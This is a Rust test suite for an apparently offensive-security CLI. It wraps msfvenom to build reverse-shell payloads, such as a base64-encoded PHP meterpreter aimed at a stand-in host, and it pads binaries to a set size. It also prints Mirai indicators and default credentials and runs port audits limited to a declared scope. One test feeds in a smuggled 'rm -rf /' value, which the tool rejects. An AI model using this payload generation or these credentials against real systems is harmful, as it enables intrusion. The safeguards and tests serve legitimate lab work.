mod common;

use std::fs;
use std::path::PathBuf;

use common::{home, payload_args, pe_blob, recording_stub, sha256};
use serde_json::Value;

#[test]
fn doctor_carrier_reports_the_flutter_pins() {
    let home = home();
    let (out, json) = home.json(&["doctor", "--carrier"]);
    // No Flutter/Java/Android SDK in the test home: the report must fail, not pretend.
    assert_eq!(out.status.code(), Some(1));
    assert_eq!(json["ok"], false);
    assert!(json["tools"].is_array());
    let pins = json["pins"].as_array().unwrap();
    assert!(pins
        .iter()
        .any(|p| p["name"] == "gradle wrapper pin" && p["ok"] == true));
    assert!(pins.iter().any(|p| p["name"] == "flutter pin"));
    assert!(pins.iter().any(|p| p["name"] == "java pin"));
}

#[test]
fn dry_run_prints_argv_without_running_the_tool() {
    let home = home();
    home.touch_stub();

    let (out, json) = home.json(&[
        "payload",
        "web_php",
        "--lhost",
        "h.example",
        "--lport",
        "8080",
        "--encoder",
        "php/base64",
        "--out",
        "shell.php",
        "--dry-run",
    ]);
    assert!(out.status.success());
    let argv: Vec<&str> = json["argv"]
        .as_array()
        .unwrap()
        .iter()
        .map(|v| v.as_str().unwrap())
        .collect();
    assert_eq!(
        argv[1..],
        [
            "-p",
            "php/meterpreter/reverse_tcp",
            "LHOST=h.example",
            "LPORT=8080",
            "-e",
            "php/base64",
            "-f",
            "php",
            "-o",
            "shell.php"
        ]
    );
    assert_eq!(json["artifact"]["kind"], "TEXT");
    assert!(json["artifact"]["sha256"].is_null());
    assert!(!home.path.join("ran").exists());
}

#[test]
fn encoder_and_custom_out_are_forwarded_and_text_is_published() {
    let home = home();
    let text = b"#!/usr/bin/php\n<?php echo 1;\n";
    let blob = home.path.join("shell.txt");
    fs::write(&blob, text).unwrap();
    home.stub(&recording_stub(&home, &blob));

    let (out, json) = home.json(&[
        "payload",
        "web_php",
        "--lhost",
        "h.example",
        "--lport",
        "8080",
        "--encoder",
        "php/base64",
        "--out",
        "shell.php",
    ]);
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert_eq!(json["artifact"]["kind"], "TEXT");
    assert_eq!(json["artifact"]["sha256"], sha256(text));
    assert!(home.read("argv.txt").contains("-e\nphp/base64\n"));
    assert!(home.path.join("output/shell.php").is_file());
}

#[test]
fn doctor_reports_versions_and_missing_tools() {
    let home = home();
    let blob = pe_blob(&home);
    home.stub(&recording_stub(&home, &blob));

    let (out, json) = home.json(&["doctor"]);
    assert_eq!(out.status.code(), Some(1));
    assert_eq!(json["ok"], false);
    let tools: Vec<&Value> = json["tools"].as_array().unwrap().iter().collect();
    let msf = tools.iter().find(|t| t["name"] == "msfvenom").unwrap();
    assert_eq!(
        (
            msf["found"].as_bool(),
            msf["version_ok"].as_bool(),
            msf["perms_ok"].as_bool()
        ),
        (Some(true), Some(true), Some(true))
    );
    assert_eq!(msf["version"], "6.4.0");
    assert_eq!(msf["min_version"], "6.3.0");
    assert!(msf["path"].as_str().unwrap().contains("msfvenom"));
    let java = tools.iter().find(|t| t["name"] == "java").unwrap();
    assert_eq!(
        (java["found"].as_bool(), java["version_ok"].as_bool()),
        (Some(false), Some(false))
    );
    assert_eq!(java["fix"], "thetustrat doctor --fix java");
    assert_eq!(tools.len(), thetustrat::tools::all().len());
}

#[test]
fn doctor_fix_without_a_pinned_download_only_prints_instructions() {
    let home = home();
    let (out, json) = home.json(&["doctor", "--fix"]);
    assert_eq!(out.status.code(), Some(1));
    assert_eq!(json["ok"], false);
    let fixes = json["fixes"].as_array().unwrap();
    assert!(
        fixes.iter().all(|f| f["action"] == "instructions"),
        "{fixes:?}"
    );
    let msf = fixes.iter().find(|f| f["tool"] == "msfvenom").unwrap();
    let detail = msf["detail"].as_str().unwrap();
    assert!(
        detail.contains("`sudo apt install metasploit-framework`"),
        "{detail}"
    );
    assert!(
        detail.contains("`brew install --cask metasploit`"),
        "{detail}"
    );
    assert!(detail.contains("tools/msfvenom/bin/msfvenom"), "{detail}");
    let java = fixes.iter().find(|f| f["tool"] == "java").unwrap();
    assert!(java["detail"].as_str().unwrap().contains("openjdk-17"));
    assert!(!home.path.join("tools/msfvenom/bin/msfvenom").exists());
    assert!(!home.path.join("ran").exists());

    let (out, json) = home.json(&["doctor", "--fix", "--dry-run", "msfvenom"]);
    assert_eq!(out.status.code(), Some(1));
    assert_eq!(json["tools"].as_array().unwrap().len(), 1);
    assert_eq!(json["fixes"].as_array().unwrap().len(), 1);

    let (out, json) = home.json(&["doctor", "nope"]);
    assert_eq!(out.status.code(), Some(1));
    assert_eq!(json["code"], "tool");

    let (out, json) = home.json(&["doctor"]);
    assert!(json["fixes"].is_null());
    assert_eq!(out.status.code(), Some(1));
}

#[test]
fn pump_cli_writes_a_file_of_the_exact_size() {
    let home = home();
    let input = pe_blob(&home);
    let out = home.path.join("blob.pumped.bin");
    let input_s = input.to_str().unwrap();
    let out_s = out.to_str().unwrap();
    let (res, json) = home.json(&["pump", input_s, "--target", "5000", "--out", out_s]);
    assert!(res.status.success());
    assert_eq!(fs::metadata(&out).unwrap().len(), 5000);
    assert_eq!(json["artifact"]["path"], out_s);
    assert_eq!(json["artifact"]["bytes"], 5000);
    assert_eq!(json["artifact"]["kind"], "PE");
    let data = fs::read(&out).unwrap();
    assert_eq!(json["artifact"]["sha256"], sha256(&data));
    assert_eq!(data[..68], fs::read(&input).unwrap()[..]);
    assert!(data[68..].iter().all(|&b| b == 0));
    let manifest = fs::read_to_string(json["manifest"].as_str().unwrap()).unwrap();
    assert!(manifest.contains("\"target\": 5000"), "{manifest}");
    assert_eq!(fs::read(&input).unwrap().len(), 68, "input untouched");

    let other = home.path.join("x.dat");
    fs::copy(&input, &other).unwrap();
    let (res, json) = home.json(&["pump", other.to_str().unwrap(), "--target", "68"]);
    assert!(res.status.success());
    assert!(json["artifact"]["path"]
        .as_str()
        .unwrap()
        .ends_with("/x.pumped.dat"));

    let (res, json) = home.json(&["pump", input_s, "--target", "5000", "--max", "1000"]);
    assert_eq!(res.status.code(), Some(1));
    assert!(json["message"].as_str().unwrap().contains("exceeds limit"));
    let (res, json) = home.json(&["pump", input_s, "--target", "67"]);
    assert_eq!(res.status.code(), Some(1));
    assert!(json["message"].as_str().unwrap().contains("smaller"));

    let planned = home.path.join("planned.bin");
    let (res, json) = home.json(&[
        "pump",
        input_s,
        "--target",
        "5000",
        "--out",
        planned.to_str().unwrap(),
        "--dry-run",
    ]);
    assert!(res.status.success());
    assert_eq!(json["artifact"]["kind"], "PE");
    assert!(json["artifact"]["sha256"].is_null());
    assert!(!planned.exists());
}

#[test]
fn verify_cli_identifies_pe_and_zip() {
    let home = home();
    let mut pe = vec![0u8; 0x40];
    pe[..2].copy_from_slice(b"MZ");
    pe[0x3c..0x40].copy_from_slice(&0x40u32.to_le_bytes());
    pe.extend_from_slice(b"PE\0\0");
    pe.extend_from_slice(&0x8664u16.to_le_bytes());
    let exe = home.path.join("a.exe");
    fs::write(&exe, &pe).unwrap();
    let (res, json) = home.json(&["verify", exe.to_str().unwrap()]);
    assert!(res.status.success());
    assert_eq!(json["kind"], "PE");
    assert_eq!(json["bytes"], pe.len());
    assert_eq!(json["sha256"], sha256(&pe));
    assert!(json["entropy"]
        .as_f64()
        .is_some_and(|e| (0.0..=8.0).contains(&e)));
    assert_eq!(json["pe"]["offset"], 64);
    assert_eq!(json["pe"]["machine"], "0x8664");
    assert_eq!(json["pe"]["arch"], "x86-64");

    let zip = home.path.join("a.war");
    fs::write(&zip, b"PK\x03\x04rest").unwrap();
    let (res, json) = home.json(&["verify", zip.to_str().unwrap()]);
    assert!(res.status.success());
    assert_eq!(json["kind"], "ZIP");
    assert!(json["pe"].is_null());

    let elf = home.path.join("a.elf");
    fs::write(&elf, b"\x7fELF\x02").unwrap();
    let (_, json) = home.json(&["verify", elf.to_str().unwrap()]);
    assert_eq!(json["kind"], "ELF");

    let (res, json) = home.json(&["verify", home.path.join("nope").to_str().unwrap()]);
    assert_eq!(res.status.code(), Some(1));
    assert_eq!(json["code"], "io");
    let empty = home.path.join("empty");
    fs::write(&empty, b"").unwrap();
    let (res, json) = home.json(&["verify", empty.to_str().unwrap()]);
    assert_eq!(res.status.code(), Some(1));
    assert_eq!(json["code"], "verification_failed");
}

#[test]
fn manifest_is_written_after_payload_without_secrets() {
    let home = home();
    let blob = pe_blob(&home);
    home.stub(&recording_stub(&home, &blob));
    let (out, json) = home.json(&payload_args("windows_x64_exe"));
    assert!(out.status.success());

    let runs = fs::canonicalize(home.path.join("output/runs")).unwrap();
    let manifest = PathBuf::from(json["manifest"].as_str().unwrap());
    assert_eq!(manifest.parent().unwrap().parent().unwrap(), runs);
    assert_eq!(manifest.file_name().unwrap(), "manifest.json");
    let text = fs::read_to_string(&manifest).unwrap();
    assert!(!text.contains("pass:"), "{text}");
    assert!(!text.contains("must-not-leak"), "{text}");
    let m: Value = serde_json::from_str(&text).unwrap();
    let data = fs::read(&blob).unwrap();
    let mut parts = m["run_id"].as_str().unwrap().split('-');
    let secs = parts.next().unwrap();
    let hex = parts.next().unwrap();
    let _seq = parts.next().unwrap();
    assert_eq!(
        secs.parse::<u64>().unwrap(),
        m["started_at"].as_u64().unwrap()
    );
    assert_eq!(hex.len(), 6);
    assert_eq!(
        manifest,
        runs.join(m["run_id"].as_str().unwrap())
            .join("manifest.json")
    );
    assert_eq!(m["artifacts"].as_array().unwrap().len(), 1);
    assert_eq!(m["artifacts"][0]["path"], json["artifact"]["path"]);
    assert_eq!(m["artifacts"][0]["sha256"], sha256(&data));
    assert_eq!(m["artifacts"][0]["bytes"], data.len());
    assert_eq!(m["artifacts"][0]["kind"], "PE");
    assert_eq!(m["artifacts"][0]["argv_redacted"], json["argv"]);
    assert_eq!(m["tool_versions"]["msfvenom"], "6.4.0");
    assert_eq!(m["params"]["route"], "windows_x64_exe");
    assert_eq!(m["params"]["lhost"], "10.0.0.5");
    assert_eq!(m["params"]["lport"], 4444);
}

#[test]
fn invalid_out_names_are_rejected_before_running_anything() {
    let home = home();
    home.touch_stub();

    for (extra, reason) in [
        (&["--out", "../evil"][..], "leading dot"),
        (&["--out", "/tmp/x"][..], "path separator"),
        (&["--out=-x"][..], "leading dash"),
        (&["--out", "a..b"][..], "`..`"),
    ] {
        let mut args = payload_args("cmd_sh");
        args.extend_from_slice(extra);
        let (res, json) = home.json(&args);
        let out = extra.last().unwrap();
        assert_eq!(res.status.code(), Some(1), "{out}");
        assert_eq!(json["code"], "spec", "{out}");
        assert_eq!(json["field"], "/out", "{out}");
        assert!(json["reason"].as_str().unwrap().contains(reason), "{out}");
    }
    let args = [
        "payload",
        "cmd_sh",
        "--lhost",
        "10.0.0.5; rm -rf /",
        "--lport",
        "4444",
    ];
    let (_, json) = home.json(&args);
    assert_eq!(json["code"], "spec");
    assert_eq!(json["field"], "/lhost");
    assert!(!home.path.join("ran").exists());
}

#[test]
fn config_subcommand_prints_effective_config() {
    let home = home();
    let (out, json) = home.json(&["config"]);
    assert!(out.status.success());
    assert_eq!(
        json["output_dir"],
        home.path.join("output").to_str().unwrap()
    );
    assert_eq!(json["system_paths"], false);
    assert_eq!(json["timeouts"]["msfvenom"], 120);
    assert_eq!(json["timeouts"]["flutter"], 1800);
}

#[test]
fn verify_reports_elf_and_macho_architecture() {
    let home = home();

    let mut elf = vec![0u8; 64];
    elf[..4].copy_from_slice(b"\x7fELF");
    elf[4] = 2; // ELFCLASS64
    elf[5] = 1; // little endian
    elf[18..20].copy_from_slice(&0x3e_u16.to_le_bytes());
    let path = home.path.join("a.elf");
    fs::write(&path, &elf).unwrap();
    let (out, json) = home.json(&["verify", path.to_str().unwrap()]);
    assert!(out.status.success());
    assert_eq!(json["kind"], "ELF");
    assert_eq!(json["elf"]["bits"], 64);
    assert_eq!(json["elf"]["arch"], "x86-64");
    assert_eq!(json["elf"]["machine"], "0x003e");

    let mut macho = vec![0u8; 32];
    macho[..4].copy_from_slice(&[0xcf, 0xfa, 0xed, 0xfe]);
    macho[4..8].copy_from_slice(&0x0100_000c_i32.to_le_bytes());
    let path = home.path.join("a.macho");
    fs::write(&path, &macho).unwrap();
    let (out, json) = home.json(&["verify", path.to_str().unwrap()]);
    assert!(out.status.success());
    assert_eq!(json["kind"], "MACHO");
    assert_eq!(json["macho"]["bits"], 64);
    assert_eq!(json["macho"]["arch"], "ARM64");

    let mut macho32 = vec![0u8; 32];
    macho32[..4].copy_from_slice(&[0xce, 0xfa, 0xed, 0xfe]);
    macho32[4..8].copy_from_slice(&7_i32.to_le_bytes());
    let path = home.path.join("a32.macho");
    fs::write(&path, &macho32).unwrap();
    let (_, json) = home.json(&["verify", path.to_str().unwrap()]);
    assert_eq!(json["kind"], "MACHO");
    assert_eq!(json["macho"]["bits"], 32);
    assert_eq!(json["macho"]["arch"], "x86");
}

#[test]
fn iocs_lists_the_presets_and_prints_their_artifacts() {
    let home = home();

    let (out, json) = home.json(&["iocs"]);
    assert!(out.status.success());
    assert_eq!(json["presets"][0], "mirai");

    let (out, json) = home.json(&["iocs", "--preset", "mirai"]);
    assert!(out.status.success());
    assert_eq!(json["table_key"], "0xDEADBEEF");
    assert_eq!(json["effective_xor_byte"], "0x22");
    assert!(json["ports"]
        .as_array()
        .unwrap()
        .iter()
        .any(|p| p == &serde_json::json!(23)));

    let (out, json) = home.json(&["iocs", "--preset", "mirai", "--format", "credentials"]);
    assert!(out.status.success());
    let creds = json["credentials"].as_array().unwrap();
    assert!(creds.len() >= 60, "{}", creds.len());
    assert!(creds
        .iter()
        .any(|c| c["user"] == "root" && c["password"] == "admin"));

    // The YARA rule is raw text, not JSON.
    let out = home.run(&["iocs", "--preset", "mirai", "--format", "yara"]);
    assert!(out.status.success());
    assert!(String::from_utf8_lossy(&out.stdout).contains("rule Mirai_StringTable_Xor22"));

    let (out, json) = home.json(&["iocs", "--preset", "nope"]);
    assert_eq!(out.status.code(), Some(1));
    assert_eq!(json["code"], "spec");
    assert_eq!(json["field"], "/preset");
}

#[test]
fn audit_inventories_the_lab_scope_and_reports_the_evidence() {
    use std::io::Write;

    let home = home();
    // A listener in the test process: the CLI connects to it and reads its banner.
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    std::thread::spawn(move || {
        if let Ok((mut stream, _)) = listener.accept() {
            let _ = stream.write_all(b"SSH-2.0-OpenSSH_9.6\r\n");
        }
    });
    std::fs::write(
        home.path.join("scope.toml"),
        "allowed_cidrs = [\"127.0.0.0/8\"]\n",
    )
    .unwrap();

    let (out, json) = home.json(&[
        "audit",
        "--cidr",
        "127.0.0.1/32",
        "--ports",
        &port.to_string(),
    ]);
    assert!(out.status.success(), "{json}");
    let report_path = json["artifact"]["path"].as_str().unwrap();
    let report = std::fs::read_to_string(report_path).unwrap();
    assert!(report.contains("SSH-2.0-OpenSSH_9.6"), "{report}");
    assert!(report.contains("\"open\": true"), "{report}");
    assert!(json["artifact"]["sha256"].is_string());
    assert!(
        json["manifest"].is_string(),
        "the audit is traceable: {json}"
    );
}

#[test]
fn audit_refuses_to_run_without_a_declared_scope() {
    let home = home();
    let (out, json) = home.json(&["audit", "--cidr", "10.0.0.0/30"]);
    assert_eq!(out.status.code(), Some(1));
    assert_eq!(json["field"], "/scope");
}
